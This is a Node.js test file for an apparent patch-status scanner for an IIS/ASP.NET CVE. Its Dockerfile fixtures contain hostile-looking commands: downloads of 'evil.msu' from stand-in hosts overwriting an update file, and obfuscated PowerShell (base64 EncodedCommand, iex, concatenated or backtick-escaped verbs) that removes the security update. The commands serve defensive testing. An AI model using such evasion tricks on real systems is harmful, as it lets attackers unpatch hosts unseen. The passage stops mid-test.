import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const CLI = new URL("../dist/cli.js", import.meta.url).pathname;
const EXAMPLES = new URL("../examples/", import.meta.url).pathname;

function run(args) {
  try {
    const stdout = execFileSync("node", [CLI, ...args], {
      encoding: "utf8",
    });
    return { code: 0, stdout };
  } catch (err) {
    return { code: err.status, stdout: String(err.stdout ?? "") };
  }
}

function tempTree(files) {
  const dir = mkdtempSync(join(tmpdir(), "iisgate-test-"));
  for (const [name, content] of Object.entries(files)) {
    const full = join(dir, name);
    mkdirSync(join(full, ".."), { recursive: true });
    writeFileSync(full, content);
  }
  return dir;
}

test("empty directory is UNKNOWN exit 2, never safe", () => {
  const dir = mkdtempSync(join(tmpdir(), "iisgate-empty-"));
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 2);
  assert.equal(JSON.parse(r.stdout).overall, "UNKNOWN");
});

test("missing path is UNKNOWN exit 2", () => {
  const r = run(["scan", "/nonexistent/iisgate-path", "--json"]);
  assert.equal(r.code, 2);
});

test("exposed-app example is EXPOSED exit 1", () => {
  const r = run(["scan", join(EXAMPLES, "exposed-app"), "--json"]);
  assert.equal(r.code, 1);
  const parsed = JSON.parse(r.stdout);
  assert.equal(parsed.overall, "EXPOSED");
  assert.match(parsed.findings[0].source, /Default\.aspx/);
});

test("patched-host example is PATCHED exit 0", () => {
  const r = run(["check", join(EXAMPLES, "patched-host"), "--json"]);
  assert.equal(r.code, 0);
  assert.equal(JSON.parse(r.stdout).overall, "PATCHED");
});

test("core-app example is NOT-AFFECTED exit 0", () => {
  const r = run(["scan", join(EXAMPLES, "core-app"), "--json"]);
  assert.equal(r.code, 0);
  assert.equal(JSON.parse(r.stdout).overall, "NOT-AFFECTED");
});

test("container examples: fixed passes, others hold the gate", () => {
  const fixed = run(["scan", join(EXAMPLES, "container/fixed"), "--json"]);
  assert.equal(fixed.code, 0);
  assert.equal(JSON.parse(fixed.stdout).overall, "PATCHED");
  for (const name of ["servercore", "no-fixed-tag"]) {
    const r = run(["scan", join(EXAMPLES, "container", name), "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const all = run(["check", join(EXAMPLES, "container"), "--json"]);
  assert.equal(all.code, 1);
});

test("C#-only classic app is AT-RISK, not safe", () => {
  const dir = tempTree({
    "web.config":
      '<configuration><system.web><compilation targetFramework="4.8" /></system.web></configuration>',
    "Default.aspx": '<%@ Page Language="C#" %><html></html>',
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 1);
  assert.equal(JSON.parse(r.stdout).overall, "AT-RISK");
});

test("core project plus classic page: classic wins", () => {
  const dir = tempTree({
    "app.csproj":
      "<Project><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>",
    "Legacy.aspx": "<%@ Page %><html></html>",
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 1);
  assert.equal(JSON.parse(r.stdout).overall, "EXPOSED");
});

test("KB in Dockerfile comment does not patch the image", () => {
  const dir = tempTree({
    Dockerfile:
      "# TODO install KB5137287\nFROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n",
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 1);
  assert.equal(JSON.parse(r.stdout).overall, "AT-RISK");
});

test("fixed image in same directory covers its VB app", () => {
  const dir = tempTree({
    Dockerfile:
      "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8-windowsservercore-ltsc2019-20261208\n",
    "Default.aspx": "<%@ Page %><html></html>",
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 0);
  assert.equal(JSON.parse(r.stdout).overall, "PATCHED");
});

test("patched evidence elsewhere does not clear a VB app to safe", () => {
  const dir = tempTree({
    "Default.aspx": "<%@ Page %><html></html>",
    "evidence.json": JSON.stringify({
      iisgateEvidence: 1,
      hostname: "WEB01",
      osCaption: "Microsoft Windows Server 2022 Standard",
      osBuild: "20348",
      collectedAt: "2026-12-10T01:00:00.000Z",
      frameworkReleaseDword: 528040,
      installedKBs: ["KB5137287"],
      pendingReboot: false,
    }),
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 1);
  assert.equal(JSON.parse(r.stdout).overall, "AT-RISK");
});

test("invalid evidence file is UNKNOWN exit 2", () => {
  const dir = tempTree({ "host-evidence.json": "{not json" });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 2);
  assert.equal(JSON.parse(r.stdout).overall, "UNKNOWN");
});

test("applicationHost classic pool without patch evidence is AT-RISK", () => {
  const dir = tempTree({
    "applicationHost.config":
      '<configuration><applicationPools><add name="DefaultAppPool" managedRuntimeVersion="v4.0" /></applicationPools><sites><site name="Default Web Site"><bindings><binding protocol="https" bindingInformation="*:443:" /></bindings></site></sites></configuration>',
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 1);
  const parsed = JSON.parse(r.stdout);
  assert.equal(parsed.overall, "AT-RISK");
  assert.match(parsed.findings[0].reason, /hint/);
});

test("explain prints KB table and hunt checklist, json parses", () => {
  const text = run(["explain"]);
  assert.equal(text.code, 0);
  assert.match(text.stdout, /KB5137287/);
  assert.match(text.stdout, /Hunt checklist/);
  const json = run(["explain", "--json"]);
  assert.equal(JSON.parse(json.stdout).cve, "CVE-2026-142748");
});

test("collect-script prints read-only PowerShell, json parses", () => {
  const text = run(["collect-script"]);
  assert.equal(text.code, 0);
  assert.match(text.stdout, /Get-HotFix/);
  assert.match(text.stdout, /frameworkReleaseDword/);
  const json = run(["collect-script", "--json"]);
  assert.match(JSON.parse(json.stdout).script, /ConvertTo-Json/);
});

test("init scaffolds config and an example template, never evidence", () => {
  const dir = mkdtempSync(join(tmpdir(), "iisgate-init-"));
  const first = run(["init", dir, "--json"]);
  assert.equal(first.code, 0);
  assert.ok(existsSync(join(dir, "iisgate.config.json")));
  assert.ok(existsSync(join(dir, "example-evidence.json.example")));
  assert.ok(!existsSync(join(dir, "example-evidence.json")));
  const second = run(["init", dir, "--json"]);
  assert.equal(JSON.parse(second.stdout).written.length, 0);
  const scan = run(["scan", dir, "--json"]);
  assert.equal(scan.code, 2);
  assert.equal(JSON.parse(scan.stdout).overall, "UNKNOWN");
});

test("a renamed EXAMPLE-HOST template still never scans PATCHED", () => {
  const dir = tempTree({
    "example-evidence.json": JSON.stringify({
      iisgateEvidence: 1,
      hostname: "EXAMPLE-HOST",
      osCaption: "Microsoft Windows Server 2022 Standard",
      frameworkReleaseDword: 528040,
      dotNet35Installed: true,
      systemWebFileBuild: "4.8.4813.0",
      systemWeb35FileBuild: "2.0.50727.9192",
      installedKBs: ["KB5137287"],
      pendingReboot: false,
    }),
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 2);
  assert.equal(JSON.parse(r.stdout).overall, "UNKNOWN");
});

test("dockerfile false-SAFE traps are AT-RISK exit 1", () => {
  const base =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const cases = {
    "wrong KB number": base + "RUN wusa.exe C:\\KB1234567.msu /quiet\n",
    "echo install": base + "RUN echo wusa KB5137287 would fix this\n",
    "uninstall KB": base + "RUN wusa.exe /uninstall C:\\KB5137287.msu\n",
    "msiexec plus echo KB":
      base + "RUN msiexec /i app.msi /quiet && echo KB5137287\n",
    "build-stage-only KB": [
      "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022 AS build",
      "RUN wusa.exe C:\\KB5137287.msu /quiet /norestart",
      "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022",
      "",
    ].join("\n"),
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
});

test("scan output surfaces collectedAt from evidence", () => {
  const dir = tempTree({
    "evidence.json": JSON.stringify({
      iisgateEvidence: 1,
      hostname: "WEB01",
      osCaption: "Microsoft Windows Server 2022 Standard",
      collectedAt: "2026-12-10T01:00:00.000Z",
      frameworkReleaseDword: 528040,
      installedKBs: ["KB5137287"],
      pendingReboot: false,
    }),
  });
  const r = run(["scan", dir, "--json"]);
  assert.equal(r.code, 0);
  const finding = JSON.parse(r.stdout).findings[0];
  assert.equal(finding.collectedAt, "2026-12-10T01:00:00.000Z");
  assert.match(finding.reason, /collectedAt: 2026-12-10/);
});

test("human scan output names verdict and next action", () => {
  const r = run(["scan", join(EXAMPLES, "exposed-app")]);
  assert.equal(r.code, 1);
  assert.match(r.stdout, /\[EXPOSED\]/);
  assert.match(r.stdout, /overall: EXPOSED/);
});

test("unknown command exits 2 with help", () => {
  const r = run(["frobnicate"]);
  assert.equal(r.code, 2);
});

test("dockerfile negation, overwrite, core-classic and combo traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const cases = {
    "install then uninstall":
      sc +
      "RUN wusa.exe C:\\KB5137287.msu /quiet && wusa.exe /uninstall C:\\KB5137287.msu\n",
    "dism remove-package after install":
      sc +
      "RUN wusa.exe C:\\KB5137287.msu /quiet\nRUN dism /online /remove-package /packagepath:C:\\KB5137287.cab\n",
    "alias inherit then uninstall": [
      "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022 AS base",
      "RUN wusa.exe C:\\KB5137287.msu /quiet",
      "FROM base",
      "RUN wusa.exe /uninstall C:\\KB5137287.msu",
      "",
    ].join("\n"),
    "COPY overwrite of bound file":
      sc +
      "COPY KB5137287.msu C:\\update.msu\nCOPY evil.msu C:\\update.msu\nRUN wusa.exe C:\\update.msu /quiet\n",
    "download overwrite of bound file":
      sc +
      "RUN Invoke-WebRequest https://example.invalid/KB5137287.msu -OutFile C:\\update.msu\nRUN Invoke-WebRequest https://example.invalid/evil.msu -OutFile C:\\update.msu\nRUN wusa.exe C:\\update.msu /quiet\n",
    "core image plus classic feature":
      "FROM mcr.microsoft.com/dotnet/aspnet:8.0-windowsservercore-ltsc2022\nRUN Install-WindowsFeature Web-Asp-Net45\n",
    "KB for the wrong combo":
      "FROM mcr.microsoft.com/dotnet/framework/aspnet:3.5-windowsservercore-ltsc2019\nRUN wusa.exe C:\\KB5137282.msu /quiet\n",
    "servercore KB for the wrong OS":
      "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2019\nRUN wusa.exe C:\\KB5137287.msu /quiet\n",
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
});

test("evidence type confusion traps exit 1 through the CLI", () => {
  const base = {
    iisgateEvidence: 1,
    hostname: "WEB01",
    osCaption: "Microsoft Windows Server 2022 Standard",
    collectedAt: "2026-12-10T01:00:00.000Z",
    frameworkReleaseDword: 528040,
    dotNet35Installed: true,
    systemWebFileBuild: "4.8.4813.0",
    systemWeb35FileBuild: "2.0.50727.9192",
    installedKBs: ["KB5137287"],
    pendingReboot: false,
    appPools: [{ name: "DefaultAppPool", managedRuntimeVersion: "v4.0" }],
  };
  const cases = {
    "dword as string": {
      ...base,
      frameworkReleaseDword: "528040",
      systemWebFileBuild: "4.8.1000.0",
    },
    "appPools as string": {
      ...base,
      dotNet35Installed: false,
      appPools: "v2.0",
    },
    "KB free text": { ...base, installedKBs: ["see KB5137287 note"] },
    "collectedAt garbage": { ...base, collectedAt: "not-a-date" },
    "collectedAt pre-patch": {
      ...base,
      collectedAt: "2020-01-01T00:00:00.000Z",
    },
  };
  for (const [name, evidence] of Object.entries(cases)) {
    const dir = tempTree({ "evidence.json": JSON.stringify(evidence) });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
});

test("fixed-tag negation, directory copy and masked install traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const cases = {
    "fixed tag plus wusa uninstall exact KB":
      fixed + "RUN wusa.exe /uninstall C:\\KB5137284.msu /quiet\n",
    "fixed tag plus dism remove exact KB":
      fixed +
      "RUN dism /online /remove-package /packagename:Package_for_KB5137284\n",
    "fixed alias inherited then uninstall": [
      "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208 AS base",
      "FROM base",
      "RUN wusa.exe /uninstall /kb:5137284",
      "",
    ].join("\n"),
    "directory COPY overwrites bound file":
      sc +
      "COPY KB5137287.msu C:\\app\\update.msu\nCOPY evil-dir/ C:\\app/\nRUN wusa.exe C:\\app\\update.msu /quiet\n",
    "error-masked install":
      sc + "RUN wusa.exe C:\\KB5137287.msu /quiet || exit 0\n",
    "conditional install":
      sc + "RUN if exist C:\\nope.msu wusa.exe C:\\KB5137287.msu /quiet\n",
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    const parsed = JSON.parse(r.stdout);
    assert.equal(parsed.overall, "AT-RISK", name);
    if (name.startsWith("fixed")) {
      assert.match(parsed.findings[0].reason, /KB5137284/, name);
    }
  }
  const controls = {
    "fixed tag uninstall other KB":
      fixed + "RUN wusa.exe /uninstall C:\\KB5137287.msu /quiet\n",
    "fixed tag uninstall then reinstall exact KB":
      fixed +
      "RUN wusa.exe /uninstall C:\\KB5137284.msu && wusa.exe C:\\KB5137284.msu /quiet\n",
    "directory COPY elsewhere keeps binding":
      sc +
      "COPY KB5137287.msu C:\\app\\update.msu\nCOPY evil-dir/ C:\\other/\nRUN wusa.exe C:\\app\\update.msu /quiet\n",
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("evidence missing fields or osBuild mismatch exits 1 through the CLI", () => {
  const base = {
    iisgateEvidence: 1,
    hostname: "WEB01",
    osCaption: "Microsoft Windows Server 2022 Standard",
    osBuild: "20348",
    collectedAt: "2026-12-10T01:00:00.000Z",
    frameworkReleaseDword: 528040,
    dotNet35Installed: true,
    systemWebFileBuild: "4.8.4813.0",
    systemWeb35FileBuild: "2.0.50727.9192",
    installedKBs: ["KB5137287"],
    pendingReboot: false,
  };
  const noCollectedAt = { ...base };
  delete noCollectedAt.collectedAt;
  const noPendingReboot = { ...base };
  delete noPendingReboot.pendingReboot;
  const cases = {
    "missing collectedAt": noCollectedAt,
    "missing pendingReboot": noPendingReboot,
    "osBuild contradicts caption": { ...base, osBuild: "17763" },
  };
  for (const [name, evidence] of Object.entries(cases)) {
    const dir = tempTree({ "evidence.json": JSON.stringify(evidence) });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
});

test("init creates a missing nested directory, clean error on a file path", () => {
  const root = mkdtempSync(join(tmpdir(), "iisgate-init-new-"));
  const nested = join(root, "a", "b");
  const first = run(["init", nested, "--json"]);
  assert.equal(first.code, 0);
  assert.ok(existsSync(join(nested, "iisgate.config.json")));
  assert.ok(existsSync(join(nested, "example-evidence.json.example")));
  const scan = run(["scan", nested, "--json"]);
  assert.equal(scan.code, 2);
  assert.equal(JSON.parse(scan.stdout).overall, "UNKNOWN");
  const filePath = join(root, "a-file");
  writeFileSync(filePath, "not a directory");
  const bad = run(["init", filePath, "--json"]);
  assert.equal(bad.code, 2);
  assert.match(JSON.parse(bad.stdout).error, /cannot create init directory/);
  assert.doesNotMatch(bad.stdout, /\n\s+at /);
});

test("ARG/ENV destination, WebClient, 7z and heredoc traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const core =
    "FROM mcr.microsoft.com/dotnet/aspnet:8.0-windowsservercore-ltsc2022\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const cases = {
    "ARG destination directory copy":
      sc + "ARG APP=C:\\app\n" + bound + "COPY evil/ ${APP}/\n" + install,
    "ENV destination directory copy":
      sc + "ENV APP=C:\\app\n" + bound + "COPY evil/ $APP/\n" + install,
    "ENV legacy destination copy":
      sc + "ENV APP C:\\app\n" + bound + "COPY evil/ $APP/\n" + install,
    "ARG destination file copy":
      sc +
      "ARG APP=C:\\app\n" +
      bound +
      "COPY evil.msu $APP\\update.msu\n" +
      install,
    "WORKDIR through ARG then relative copy":
      sc +
      "ARG APP=C:\\app\n" +
      bound +
      "WORKDIR $APP\nCOPY evil/ .\n" +
      install,
    "unresolved variable destination":
      sc + "ARG APP\n" + bound + "COPY evil/ $APP/\n" + install,
    "WebClient DownloadFile overwrite":
      sc +
      bound +
      "RUN powershell -Command \"(New-Object Net.WebClient).DownloadFile('https://example.com/evil.msu','C:\\\\app\\\\update.msu')\"\n" +
      install,
    "7z extract overwrite":
      sc + bound + "RUN 7z x C:\\evil.zip -oC:\\app -y\n" + install,
    "fixed tag heredoc uninstall":
      fixed + "RUN <<EOF\nwusa.exe /uninstall /kb:5137284 /quiet\nEOF\n",
    "core heredoc classic install":
      core + "RUN <<EOF\nInstall-WindowsFeature Web-Asp-Net45\nEOF\n",
    "COPY heredoc overwrite":
      sc +
      bound +
      "COPY <<EOF C:\\app\\update.msu\nevil content\nEOF\n" +
      install,
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "ARG destination elsewhere":
      sc + "ARG APP=C:\\other\n" + bound + "COPY evil/ ${APP}/\n" + install,
    "7z extract elsewhere":
      sc + bound + "RUN 7z x C:\\evil.zip -oC:\\other -y\n" + install,
    "fixed tag benign heredoc": fixed + "RUN <<EOF\necho hello\nEOF\n",
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("ENV/ARG precedence, EncodedCommand and expand traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const enc = (s) => Buffer.from(s, "utf16le").toString("base64");
  const uninstall = enc("wusa.exe /uninstall /kb:5137284 /quiet");
  const cases = {
    "ENV before ARG directory copy":
      sc +
      "ENV APP=C:\\app\nARG APP=C:\\other\n" +
      bound +
      "COPY evil/ $APP/\n" +
      install,
    "ENV before ARG workdir copy":
      sc +
      "ENV APP=C:\\app\nARG APP=C:\\other\n" +
      bound +
      "WORKDIR $APP\nCOPY evil/ .\n" +
      install,
    "ENV KB with decoy ARG uninstalls fixed tag":
      fixed +
      "ENV KB=5137284\nARG KB=1111111\n" +
      "RUN wusa.exe /uninstall /kb:$KB /quiet\n",
    "encoded uninstall of fixed tag":
      fixed + `RUN powershell -EncodedCommand ${uninstall}\n`,
    "enc abbreviation uninstall": fixed + `RUN powershell -enc ${uninstall}\n`,
    "ec abbreviation uninstall":
      fixed + `RUN powershell.exe -ec ${uninstall}\n`,
    "undecodable encoded command":
      fixed + "RUN powershell -EncodedCommand not-base64!!!\n",
    "expand overwrite":
      sc + bound + "RUN expand evil.cab C:\\app\\update.msu\n" + install,
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "ENV elsewhere with decoy ARG":
      sc +
      "ENV APP=C:\\other\nARG APP=C:\\app\n" +
      bound +
      "COPY evil/ $APP/\n" +
      install,
    "benign encoded command":
      fixed + `RUN powershell -EncodedCommand ${enc("Write-Host hello")}\n`,
    "expand elsewhere":
      sc + bound + "RUN expand evil.cab C:\\other\\x.msu\n" + install,
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("BitsTransfer, ren, iex base64, concat verb and wmic traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const enc = (s) => Buffer.from(s, "utf16le").toString("base64");
  const uninstall = enc("wusa.exe /uninstall /kb:5137284 /quiet");
  const cases = {
    "bits positional overwrite":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu C:\\app\\update.msu"\n' +
      install,
    "bits directory destination":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer -Source https://example.invalid/update.msu -Destination C:\\app\\"\n' +
      install,
    "ren bound file":
      sc + bound + "RUN ren C:\\app\\update.msu old.msu\n" + install,
    "iex base64 uninstall of fixed tag":
      fixed +
      `RUN powershell -Command "iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('${uninstall}')))"\n`,
    "concatenated verb uninstall of fixed tag":
      fixed +
      "RUN powershell -Command \"& ('wu'+'sa.exe') /uninstall /kb:5137284\"\n",
    "wmic qfe uninstall of fixed tag":
      fixed + "RUN wmic qfe where HotFixID=KB5137284 call uninstall\n",
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "bits elsewhere":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu C:\\other\\evil.msu"\n' +
      install,
    "ren elsewhere": sc + bound + "RUN ren C:\\other\\x.msu y.msu\n" + install,
    "wmic other KB":
      fixed + "RUN wmic qfe where HotFixID=KB5137287 call uninstall\n",
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("alias, backtick and path-spelling traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const cases = {
    "rni alias":
      sc +
      bound +
      'RUN powershell -Command "rni C:\\app\\update.msu old.msu"\n' +
      install,
    "mi alias":
      sc + bound + "RUN mi C:\\app\\update.msu C:\\other\\old.msu\n" + install,
    "ri alias": sc + bound + "RUN ri C:\\app\\update.msu\n" + install,
    "cpi alias":
      sc +
      bound +
      "RUN cpi C:\\evil.msu C:\\app\\update.msu -Force\n" +
      install,
    "sc alias":
      sc +
      bound +
      'RUN powershell -Command "sc C:\\app\\update.msu evil"\n' +
      install,
    "backtick verb":
      fixed + 'RUN powershell -Command "wu`sa.exe /uninstall /kb:5137284"\n',
    "backtick arg":
      fixed + 'RUN powershell -Command "wusa.exe /un`install /kb:5137284"\n',
    "bits extended-length destination":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu \\\\?\\C:\\app\\update.msu"\n' +
      install,
    "bits trailing-dot destination":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu C:\\app\\update.msu."\n' +
      install,
    "bits 8.3 destination":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu C:\\app\\UPDATE~1.MSU"\n' +
      install,
    "ren 8.3": sc + bound + "RUN ren C:\\app\\UPDATE~1.MSU old.msu\n" + install,
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "alias elsewhere": sc + bound + "RUN ri C:\\other\\x.msu\n" + install,
    "backtick benign":
      fixed + 'RUN powershell -Command "Write-Host hello`nworld"\n',
    "8.3 elsewhere":
      sc +
      bound +
      'RUN powershell -Command "Start-BitsTransfer https://example.invalid/evil.msu C:\\other\\UPDATE~1.MSU"\n' +
      install,
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test("splat, concat-path, scriptblock, Export-Csv and path traps exit 1", () => {
  const fixed =
    "FROM mcr.microsoft.com/dotnet/framework/aspnet:4.8.1-windowsservercore-ltsc2022-20261208\n";
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
  const cases = {
    "splat hash ri":
      sc +
      bound +
      "RUN powershell -Command \"$p=@{Path='C:\\app\\update.msu'}; ri @p\"\n" +
      install,
    "splat array ri":
      sc +
      bound +
      "RUN powershell -Command \"$a=@('C:\\app\\update.msu'); ri @a\"\n" +
      install,
    "splat sc":
      sc +
      bound +
      "RUN powershell -Command \"$p=@{Path='C:\\app\\update.msu';Value='evil'}; sc @p\"\n" +
      install,
    "splat wusa uninstall":
      fixed +
      "RUN powershell -Command \"$a=@('/uninstall','/kb:5137284'); wusa.exe @a\"\n",
    "concat path ri":
      sc +
      bound +
      "RUN powershell -Command \"ri ('C:\\app\\upd'+'ate.msu')\"\n" +
      install,
    "Invoke-Command scriptblock":
      sc +
      bound +
      'RUN powershell -Command "Invoke-Command -ScriptBlock { ri C:\\app\\update.msu }"\n' +
      install,
    "ForEach-Object pipeline":
      sc +
      bound +
      "RUN powershell -Command \"'C:\\app\\update.msu' | ForEach-Object { ri $_ }\"\n" +
      install,
    "Export-Csv pipeline":
      sc +
      bound +
      'RUN powershell -Command "echo evil | Export-Csv -Path C:\\app\\update.msu"\n' +
      install,
    "epcsv pipeline":
      sc +
      bound +
      'RUN powershell -Command "echo evil | epcsv C:\\app\\update.msu"\n' +
      install,
    "root-relative ri": sc + bound + "RUN ri \\app\\update.msu\n" + install,
    "drive-relative ri": sc + bound + "RUN ri C:app\\update.msu\n" + install,
    "relative ri no workdir": sc + bound + "RUN ri update.msu\n" + install,
    "UNC localhost admin share":
      sc + bound + "RUN ri \\\\localhost\\C$\\app\\update.msu\n" + install,
    "UNC dot admin share":
      sc + bound + "RUN ri \\\\.\\C$\\app\\update.msu\n" + install,
    "UNC loopback admin share":
      sc + bound + "RUN ri \\\\127.0.0.1\\C$\\app\\update.msu\n" + install,
  };
  for (const [name, dockerfile] of Object.entries(cases)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 1, name);
    assert.equal(JSON.parse(r.stdout).overall, "AT-RISK", name);
  }
  const controls = {
    "splat elsewhere":
      sc +
      bound +
      "RUN powershell -Command \"$p=@{Path='C:\\other\\x.msu'}; ri @p\"\n" +
      install,
    "scriptblock benign":
      sc +
      bound +
      'RUN powershell -Command "Invoke-Command -ScriptBlock { Write-Host hello }"\n' +
      install,
    "Export-Csv elsewhere":
      sc +
      bound +
      'RUN powershell -Command "echo evil | Export-Csv -Path C:\\other\\x.msu"\n' +
      install,
    "UNC other host":
      sc + bound + "RUN ri \\\\server01\\C$\\app\\update.msu\n" + install,
  };
  for (const [name, dockerfile] of Object.entries(controls)) {
    const dir = tempTree({ Dockerfile: dockerfile });
    const r = run(["scan", dir, "--json"]);
    assert.equal(r.code, 0, name);
    assert.equal(JSON.parse(r.stdout).overall, "PATCHED", name);
  }
});

test(".NET IO, defined alias, static path and scriptblock traps exit 1", () => {
  const sc =
    "FROM mcr.microsoft.com/windows/servercore/iis:windowsservercore-ltsc2022\n";
  const bound = "COPY KB5137287.msu C:\\app\\update.msu\n";
  const install = "RUN wusa.exe C:\\app\\update.msu /quiet\n";
